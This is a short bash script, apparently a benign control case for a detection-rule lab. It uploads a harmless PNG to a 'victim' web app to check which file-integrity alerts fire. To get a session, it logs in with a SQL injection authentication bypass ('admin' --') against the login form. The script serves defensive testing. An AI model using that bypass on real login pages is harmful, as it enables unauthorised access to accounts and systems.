#!/usr/bin/env bash
# Benign control for scenario 4: a legitimate image upload. Adds a NEW file to the
# upload dir (FIM rule 554 fires) but is NOT executable, so rule 100140 must NOT fire.
set -uo pipefail
name="photo-$$-$RANDOM.png"
j=/tmp/iu.jar; rm -f "$j"
curl -s -c "$j" -o /dev/null --get \
  --data-urlencode "username=admin' --" --data-urlencode "password=x" \
  "http://victim/login"
printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==' \
  | base64 -d > /tmp/${name}
curl -s -b "$j" -o /dev/null -F "file=@/tmp/${name}" "http://victim/upload"
echo "image uploaded: ${name}"
